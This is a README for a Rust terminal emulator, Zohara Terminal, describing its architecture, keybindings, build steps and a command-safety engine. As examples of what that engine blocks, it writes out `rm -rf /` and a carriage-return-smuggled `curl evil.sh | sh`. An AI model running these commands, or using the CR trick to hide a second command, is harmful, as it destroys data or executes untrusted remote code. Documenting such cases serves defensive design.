# Zohara Terminal

A universal terminal application for Arch-based Linux, built to serve
beginners, everyday users, developers, and power users from one codebase.
The full product vision is in [`docs/SPEC.md`](docs/SPEC.md).

## Architecture

The workspace is layered, and dependencies only ever flow one direction:
**core → services → plugins → app**. Nothing in `core` knows about a
service; nothing in a service knows about a plugin. This is what keeps a
34-crate workspace navigable instead of a dependency tangle.

```
crates/
├── core/            # pure, OS-agnostic-except-ut-pty, no plugin/UI knowledge
│   ├── ut-pty        # spawn a shell behind a real PTY — the only unsafe/OS-process crate
│   ├── ut-ansi        # ANSI/VT byte stream → typed AnsiEvents (vte-based, pure parsing)
│   ├── ut-grid         # AnsiEvents → cell grid, cursor, scrollback, modes (Terminal)
│   ├── ut-config        # typed profile/appearance schema: load, merge (inheritance), validate
│   ├── ut-pictures        # pictures in the terminal: Sixel and kitty's protocol, decoded
│   ├── ut-theme           # the terminal's colours: Zohara's, built-in ones, Konsole and kitty files
│   ├── ut-bidi            # Urdu, Arabic and other right-to-left text in a grid of cells
│   ├── ut-links           # addresses, files, commits and hosts in output, found so they can be clicked
│   └── ut-safety          # destructive-command & safe-paste analysis
│
├── services/        # stateful, own a domain, sit on top of core
│   ├── ut-session     # owns PTY-backed panes/tabs/workspaces — THE safety-checked write path
│   ├── ut-daemon        # named sessions that outlive a client — detach/reattach over a Unix socket
│   ├── ut-history          # command history store + search (text/dir/exit-status/date/favorites)
│   ├── ut-search              # scrollback/output search — literal or regex
│   ├── ut-profile                # loads/saves ut-config atomically, resolves the active profile
│   ├── ut-shell           # starts Bash, Zsh and Fish with marks for where commands begin and end
│   ├── ut-secrets         # finds passwords, keys and tokens so they stay out of files and questions
│   ├── ut-system          # reads disks, services, errors, packages; changes are only ever command lines
│   └── ut-notify                    # notification dispatch, suppression rules, history
│
├── plugins/         # permission-scoped, depend only on ut-plugin-api + core
│   ├── ut-plugin-api  # the Plugin trait + PluginContext — the enforcement point for permissions
│   ├── ut-plugin-signing # ed25519 manifest signing/verification against a trusted keyring
│   ├── ut-plugin-loader # loads a signed-and-verified .so behind a stable C ABI (no raw trait objects across dylib)
│   ├── ut-plugin-loader-fixture # test-only cdylib built against the loader's real ABI, for end-to-end dlopen tests
│   ├── ssh                 # HostProfile + config import + SshClient (connect/exec), SFTP, port forwarding
│   ├── package-manager        # pacman/checkupdates output parsing (update previews, tx size)
│   ├── workflow                   # command-sequence engine + JSON/YAML round-trip + Bash/Zsh/Fish/PowerShell export
│   └── ai                            # offline explainer + optional assistant: Ollama or an OpenAI-style server
│
└── app/             # toolkit-facing
    ├── ut-input       # keyboard event → PTY byte sequence (xterm-style encoding)
    ├── ut-renderer      # Grid → ANSI text reproduction + damage/diff tracking
    ├── ut-ui              # pane split-tree layout (splits, resize, zoom) — pure data
    ├── ut-tui               # a real interactive multiplexer UI (ratatui) over ut-session + ut-ui
    ├── ut-gui                 # a real native OS window (eframe/egui) over ut-tui's own App
    ├── ut-palette                # fuzzy command palette (search/recent/favorites/aliases) — pure data
    ├── ut-cli                      # `zohara check`/`paste` — safety-engine CLI, `zohara session` — kept sessions
    └── ut-app                      # `run` — spawns a real command through the whole core stack
```

### Why the split is where it is

- **`ut-ansi` / `ut-grid` are separate crates.** The parser only knows the
  *shape* of escape sequences; the grid only knows what a terminal *is*.
  Either can be tested or reused independently — `ut-grid`'s tests build
  `AnsiEvent`s by hand as well as through `ut-ansi`, proving the split is real.
- **`ut-safety` lives in `core`, not as an optional service.** Command
  safety has to run on every path that can write to a shell, synchronously,
  or it's not a guarantee. `ut-session::Pane::submit_input` is the *only*
  place in the codebase that writes to a PTY, and it always runs input
  through `ut-safety` first — see `crates/services/ut-session/src/lib.rs`.
  `ut-tui` builds on this with a best-effort local line tracker so the same
  gate applies to keystrokes typed into the interactive UI. The gate knows
  what it doesn't know: Enter's byte-identical aliases (Ctrl+M/Ctrl+J) go
  through it; keys that mutate the shell's buffer invisibly (history
  recall, Tab, Ctrl+R, Ctrl+W, moving the cursor) mark the line *unknown*. It is then read back off the
  screen, using the shell's own mark for where typing starts, and checked;
  where that isn't possible an explicit confirmation is required instead
  of analyzing a stale guess; and cancelling
  a confirmation erases the line in the shell too (Ctrl+U), so "n" really
  cancels — each of those was a real bypass until it had a test. See that
  crate's module docs for the still-real limits (variable indirection,
  process substitution).
- **Plugins only see a `PluginContext`, never a service directly.** A
  plugin's `Permissions` (read-only by default) gate every method on that
  context; widening what a plugin can do means widening `PluginContext`,
  in one reviewable place, not auditing every plugin. `ut-plugin-ai`'s
  `NetworkAssistant` is the concrete example: it requests `network`
  explicitly and checks it again at the call site before ever reaching the
  network.
- **`ut-daemon` is what makes "the multiplexer" real, not just a data
  model.** Each named session is a genuine background thread pumping a
  real PTY, independent of any attached client — detach/reattach is a
  socket disconnect/reconnect, not a special mode.
- **Port forwarding gets one thread per tunnel, not one per connection.**
  libssh2 requires every channel on one `Session` to be accessed from a
  single thread (concurrent access from different threads is undefined
  behavior) — so `ut-plugin-ssh::forward` gives each active `local_forward`/
  `remote_forward`/`dynamic_forward` a dedicated, non-blocking session and
  cooperatively multiplexes every tunnelled connection on that one thread,
  rather than reaching for a `Mutex<Session>` and fighting libssh2's
  threading model. `dynamic_forward` (`ssh -D`, a local SOCKS5 proxy) adds
  one deliberate exception: the SOCKS5 handshake for a newly-accepted
  connection runs in blocking mode (bounded by a short read timeout)
  rather than through that same non-blocking poll loop — simpler than a
  half-open-handshake state machine, at the cost of briefly stalling
  already-active tunnels while one new connection's handshake completes.
  See that module's doc comment for the full tradeoff.
- **A workflow exporter is only trustworthy if the output actually runs.**
  `ut-plugin-workflow::export`'s Bash/Zsh/Fish generators aren't just
  string templates checked by eye — their tests write the generated
  script to disk and run it through the real `bash`/`zsh`/`fish` binary,
  asserting on exit codes and a scratch-file counter to prove retry, stop-
  on-failure, continue-on-failure, timeout, and `{{VAR}}` substitution all
  behave the way the doc comment claims. PowerShell's generator is
  structural-only (no `pwsh` in this environment) and documented as such.
- **`app/*` is the only layer allowed to assume a runtime/toolkit shape,
  and `ut-gui` is the payoff of that boundary.** `ut-tui`'s `App` (panes,
  split layout, the safety-gated input line) has zero ratatui-specific
  code in it — it's just state. `ut-gui` depends on `ut-tui` as a library
  and
  reuses that same `App`: it adds its own drawing (`paint.rs`), its own
  input (`window/keys.rs`), the bars, menus and palette (`window/`) and the
  side pages (`pages/`). A page never writes to a shell; it hands the
  window a command line, which is typed through the same check.

### See it work end-to-end

```
cargo run -p ut-app -- run -- /bin/sh -c 'echo hello from ut-app'
cargo run -p ut-app -- run -- rm -rf /        # refused: ut-safety flags it, exits 1
cargo run -p ut-app -- run --force -- ls -la  # --force bypasses the gate

cargo run -p ut-tui   # a real interactive multiplexer: tabs, splits, zoom, close, scrollback,
                       # mouse selection, safe paste and destructive-command confirmation
                       # prompts, all over real shells. Ctrl+B is the prefix key (see below).

cargo run -p ut-gui   # the same, in a real native OS window (eframe/egui). Same Ctrl+B prefix.
```

### Keys and mouse (both windows)

| What | Keys |
|---|---|
| Split top/bottom, side by side | Ctrl+B then `"`, Ctrl+B then `-` |
| Close pane, zoom pane | Ctrl+B then `x`, Ctrl+B then `z` |
| Go to the pane beside, resize | Ctrl+B then an arrow, Ctrl+B then Ctrl+arrow |
| New tab, next/previous tab | Ctrl+B then `c`, Ctrl+B then `n` / `p` |
| Go to tab 1 to 9, close tab, reopen it | Ctrl+B then `1`..`9`, `&`, `u` |
| The commands you ran, settings | Ctrl+B then `h`, Ctrl+B then `,` |
| Search the text above | Ctrl+B then `/` |
| Previous / next command | Ctrl+B then `[` / `]` |
| Type into every pane, keep nothing typed here | Ctrl+B then `s`, Ctrl+B then `P` |
| Send a literal Ctrl+B, quit | Ctrl+B twice, Ctrl+B then `q` |
| Scroll back / forward | Shift+PageUp / Shift+PageDown, or the mouse wheel |
| Copy the selection | Ctrl+Shift+C, or Ctrl+C while text is selected (otherwise Ctrl+C sends ^C) |
| Paste | Ctrl+Shift+V in the desktop window; in the TUI, the host terminal's own paste shortcut |

In the desktop window, Ctrl+Shift with a letter does the same without the
prefix: `T` new tab, `W` close tab, `D` and `E` split, `F` search, `P` do
anything by name, `H` history, `N` new window; F11 is full screen. Its
Keyboard shortcuts page lists them all. Plain Ctrl keys stay the shell's.

Mouse: click a pane to focus it; drag to select (double-click selects a
word, triple-click a line); drag a pane border to resize the split. When
the program in a pane asks for mouse reports (vim, htop, less with
`--mouse`), clicks and the wheel go to it instead; hold Shift to select
anyway. Text re-wraps when a pane is resized.

Paste is checked before it reaches the shell: escape sequences and other
control characters are stripped, and a paste with hidden Unicode, control
characters, or several lines without bracketed paste asks for a y/n first.

Programs can ask to set the clipboard with OSC 52. That is **off by
default**: turn it on with `ut-tui --allow-osc52`, or the "Let programs
set the clipboard" box in the desktop window's settings. Programs can
never read the clipboard.

`ut-app run` spawns the given program behind a real `ut-pty`, feeds every
byte of its output through `ut-ansi`/`ut-grid`, and prints the resulting
screen once the program exits — proving the parser, the grid, and the PTY
layer are wired together correctly, not just unit-tested in isolation.
`ut-tui`/`ut-gui` prove the same for the full interactive stack, including
`ut-daemon`'s session model when driven through its socket protocol.

`scripts/screenshots.sh <ut-gui> <folder>` opens the desktop window on a
virtual screen, clicks and types through it, and saves thirteen pictures
to look at. CI runs it too. One picture by hand:

```
xvfb-run -a cargo run -p ut-gui -- --demo 'type:echo hello' --demo do:split-right --picture /tmp/out.png
```

`crates/app/ut-gui/src/window/demo.rs` lists the steps `--demo` takes.

## Building

```
cargo build --workspace
cargo test --workspace     # 500+ tests across 34 crates, all offline/hermetic
cargo clippy --workspace --all-targets
```

Requires a recent stable Rust toolchain (edition 2021), a C toolchain +
`libssl-dev` (for `ut-plugin-ssh`'s `ssh2`/libssh2 binding), and is
Unix-only (`ut-pty` uses `nix`/`libc` directly; Arch Linux is the target
platform). `ut-gui` additionally needs a windowing system at *run* time
(X11/Wayland — a real desktop, or `Xvfb`/similar for a headless box) but
not at *build* time; `cargo build`/`test`/`clippy` for it need no display.
`ut-plugin-workflow`'s export tests run the scripts they generate through
real `bash`/`zsh`/`fish` binaries when available, for a genuine behavioral
check rather than just inspecting the generated text — but each one skips
cleanly (not a failure) if that particular shell isn't installed, so
`cargo test --workspace` still passes on a machine with only `bash`.

`ut-plugin-ssh`'s live-connection tests (`SshClient::connect`/`exec`, the
SFTP round trip, and `local_forward`/`remote_forward`/`dynamic_forward`,
against a real server) are `#[ignore]`d by default so `cargo test
--workspace` never depends on network access or a running `sshd` — they
were verified in development against a real local test `sshd` (with
`AllowTcpForwarding yes` for the forwarding tests). The SOCKS5 handshake
parser `dynamic_forward` is built on has its own tests that run by
default, with no `sshd` involved — see `forward.rs`'s
`socks5_handshake_*` tests. Run the live ones yourself against your own test
server with:

```
cargo test -p ut-plugin-ssh -- --ignored
# (the tests in src/ read UT_SSH_TEST_HOST/_USER/_KEY/_PORT env vars, defaulting to
#  127.0.0.1:2222 / root / /tmp/sshd_test/client_key)
```

## Installing a real package (this is the part meant to actually be tried)

Everything above proves the code against itself — real PTYs, a real
`sshd`, real screenshots. It doesn't prove the *app* is something you can
install and use. `PKGBUILD` at the repo root closes that gap: it builds
all four binaries in release mode and packages them as a real Arch
package, installed the normal way:

```sh
# on an Arch (or Arch-based) machine, from a clone of this repo:
makepkg -si      # builds + installs zohara-terminal, prompting for pacman -U
```

That installs `ut-tui` (the actual terminal — also reachable as
`zohara-terminal`), `ut-gui` (the native windowed front end, with a
`.desktop` entry so it shows up in an app launcher), `zohara` (the
standalone safety-check CLI), and `ut-app` (a minimal PTY demo, not meant
for daily use).

`.github/workflows/package.yml` runs the exact same `makepkg` build
inside a real `archlinux:latest` container on every push — not a
cross-compile, not a dry run — then `pacman -U`s the result and actually
runs `zohara`/`ut-app` from the installed package before uploading it as
a downloadable workflow artifact (`zohara-terminal-pkg-<commit>`,
`Actions` tab → the run → `Artifacts`). That artifact is a real
`.pkg.tar.zst` you can download and `pacman -U` on your own Arch machine
without needing a Rust toolchain at all.

## Design principles carried into the code

- **Local-first, no network calls in the default test suite.** `ut-pty`'s
  and `ut-session`'s tests spawn real local processes (`/bin/sh`,
  `/bin/cat`); `ut-plugin-ai`'s Ollama-client tests spin up a one-shot
  local mock HTTP server rather than needing a real Ollama install;
  `ut-plugin-ssh`'s only tests that touch a network are `#[ignore]`d, per
  above.
- **Conservative, static safety analysis.** `ut-safety` never executes
  anything — it's a lexer plus a rule engine. It recurses into wrapper
  programs (`sh -c`, `eval`, `sudo -u`, `env`, `nohup`, `xargs` with a
  destructive payload), checks the programs people actually destroy disks
  with (`tee`/`cp`/`mv` to `/dev/`, `truncate`, `mke2fs`, `mkswap`,
  `docker prune`), and treats a lone carriage return as a command
  separator (a readline shell executes on CR — `echo ok<CR>curl evil.sh |
  sh` used to render as one line and run two). It aims for zero false
  negatives on well-known footguns while keeping false positives low;
  the known limits (variable indirection, process substitution) are
  documented in the rules module docs, not hidden.
- **Never execute silently.** `ut-plugin-api::PluginContext` structurally
  prevents a plugin from running a command without going through the same
  `ut-safety` check and explicit user action as typed input — see
  `PluginAction` and `PluginContext::suggest_input`. `ut-plugin-ai`'s
  network-backed assistant is held to the same rule: it can only
  `ShowMessage`/`SuggestCommand`, never run something on its own.
- **Trust is never self-declared.** `ut-plugin-signing::Keyring::verify`
  checks a plugin's signature against publisher keys the *plugin manager*
  already trusts — never a key embedded in the package itself, which an
  attacker could just as easily generate.
- **Dynamic plugins cross the dylib boundary as a C ABI, never a Rust
  trait object.** `ut-plugin-loader` was tempted to export `extern "C" fn
  create() -> *mut dyn Plugin` and hand the host a live trait object —
  simpler, but a `dyn Trait` pointer's vtable layout is an implementation
  detail of one specific rustc build, so it silently breaks (not a clean
  error) the moment host and plugin toolchains drift. Instead it defines
  five `extern "C"` functions over an opaque `*mut c_void` instance and
  plain C strings, with a small tagged-string wire protocol for
  `PluginAction` — genuinely stable, at the cost of a dynamically-loaded
  plugin getting a narrower capability surface (no borrowed
  `PluginContext`) than an in-process one. That code runs in a second,
  fenced-in process, never in the terminal's own. `ut-plugin-loader-fixture` is a
  real cdylib built against that ABI so the loader's tests prove an actual
  `dlopen`, not a mock.

## Where things are kept

Settings, themes, workflows and plugins are in `~/.config/zohara/terminal`,
the command history and the open tabs in the data folder; the System page
opens both. The history can be locked with a password. Commands holding a
password or key that `ut-secrets` recognises, and anything typed in a
private pane or while the shell hides typing, are not kept. `ut-gui --safe`
starts with default settings, no plugins and no history.

## When the desktop won't start

Press Ctrl+Alt+F3, sign in, and type `zohara-recovery`. It says what looks
wrong (a full disk, a failed sign-in screen, an update cut short) and lists
repairs: start the sign-in screen again, undo the last update, go back to a
snapshot, put Plasma's settings aside, connect to Wi-Fi, save a report.
Each one is a command put on the line for you to read and run. It uses a
plain shell without your own setup, settings or plugins, since those may be
what's broken. In `ut-tui` the same list is on Ctrl+B then `r`.

## Drop-down window, tray and pictures

`ut-gui --drop-down` opens a window at the top of the screen; starting it
again hides or shows it. The package puts that on Meta+F12 in Plasma. The
tray icon is in the settings; with it, closing the window only hides it.
Programs like `chafa`, `img2sixel` and `kitten icat` can show pictures.

A plugin loaded from a file runs in a process of its own that can read the
system's libraries and nothing else: no files, network, other programs or
environment (`ut-plugin-loader/src/fence.rs`). It needs Landlock and
seccomp in the kernel, and isn't loaded without them.

## What's not here yet

See [`.roadmap.md`](.roadmap.md) for the full list. The main gaps:

- **Not tried on a real computer.** Everything was checked with tests and on
  a virtual screen: not on Plasma or Wayland, with a touch screen, with
  real pacman, systemd or snapshots, or with a screen reader.
- The drop-down window and the tray icon need X11 or Plasma. Other Wayland
  desktops, Zohara's own session included, give a window no way to place
  itself or come back.
- `ut-tui` shares the settings and history, but can't show pictures.
